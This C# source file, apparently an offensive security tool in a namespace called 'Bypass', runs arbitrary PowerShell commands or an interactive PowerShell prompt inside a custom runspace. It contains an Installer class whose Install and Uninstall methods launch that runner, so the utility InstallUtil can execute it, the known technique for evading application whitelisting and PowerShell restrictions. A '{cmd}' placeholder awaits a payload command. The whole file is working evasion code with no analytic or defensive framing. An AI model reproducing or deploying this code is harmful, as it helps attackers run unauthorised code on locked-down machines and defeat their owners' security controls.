using System;
using System.Management.Automation;
using System.Management.Automation.Runspaces;
using System.Collections.ObjectModel;
using System.Collections;
using System.ComponentModel;
using System.Threading;
using System.IO;

namespace Bypass
{
    public class Program
    {
        public static void Main(string[] args)
        {
            if (args.Length > 0 && args[0] != null)
            {
                if (args[0] == "interactive")
                {
                    run_interactive();
                }
                else
                {
                    run(args[0]);   
                }
            }
            else
            {
                run(null);
            }
        }

        public static void run_interactive()
        {

            Stream inputStream = Console.OpenStandardInput(8192);
            Console.SetIn(new StreamReader(inputStream, Console.InputEncoding, false, 8192));
            Console.WriteLine("[*] Initializing persistent Runspace...");
            
            // 2. Establish a persistent Runspace and open it
            Runspace runspace = RunspaceFactory.CreateRunspace();
            runspace.Open();

            Console.WriteLine("[+] Unmanaged PowerShell Console Ready. Type 'exit' to quit.\n");

            // 3. Begin the Interactive Loop (REPL)
            while (true)
            {
                Console.Write("PS Unmanaged> ");
                string input = Console.ReadLine();

                if (string.IsNullOrEmpty(input)) continue;
                if (input.Trim().ToLower() == "exit") break;

                // 4. Create a fresh pipeline within the *same* open runspace for each command
                using (Pipeline pipeline = runspace.CreatePipeline())
                {
                    pipeline.Commands.AddScript(input);

                    // Ensure errors are routed out properly
                    pipeline.Commands[0].MergeMyResults(PipelineResultTypes.Error, PipelineResultTypes.Output);

                    try
                    {
                        // Invoke the command and process output line-by-line
                        Collection<PSObject> results = pipeline.Invoke();
                        foreach (PSObject obj in results)
                        {
                            if (obj != null)
                            {
                                Console.WriteLine(obj.ToString());
                            }
                        }
                    }
                    catch (Exception ex)
                    {
                        Console.ForegroundColor = ConsoleColor.Red;
                        Console.WriteLine("Pipeline Error: " + ex.Message);
                        Console.ResetColor();
                    }
                }
            }

            // 5. Clean up when exiting
            runspace.Close();            

        }
        public static String defaultCommand = "{cmd}";
        public static void run(string cmd)
        {
            Runspace rs = RunspaceFactory.CreateRunspace();
            rs.Open();
            PowerShell ps = PowerShell.Create();
            ps.Runspace = rs;            
            if (string.IsNullOrEmpty(cmd))
            {
                cmd = defaultCommand;
            }
            ps.AddScript(cmd);
            ps.Invoke();
            foreach (var err in ps.Streams.Error)
            {
                Console.Error.WriteLine(err.ToString());
            }            
            rs.Close();            
        }
    }
    [System.ComponentModel.RunInstaller(true)]
    public class Sample : System.Configuration.Install.Installer
    {
        public override void Uninstall(System.Collections.IDictionary savedState)
        {
            LaunchThread();
        }

        public override void Install(System.Collections.IDictionary savedState)
        {
            LaunchThread();
        }

        private void LaunchThread()
        {
            Thread thread = null;
            if (Context.Parameters.ContainsKey("interactive"))
            {
                thread = new Thread(new ThreadStart(Program.run_interactive));
            }
            else if (Context.Parameters.ContainsKey("cmd"))
            {
                string cmd = Context.Parameters["cmd"];
                thread = new Thread(new ThreadStart(() => Program.run(cmd)));
            }
            else
            {
                thread = new Thread(new ThreadStart(() => Program.run(null)));
            }
            if (thread != null)
            {
                thread.IsBackground = false;
                thread.Start();
            }
        }
    }
}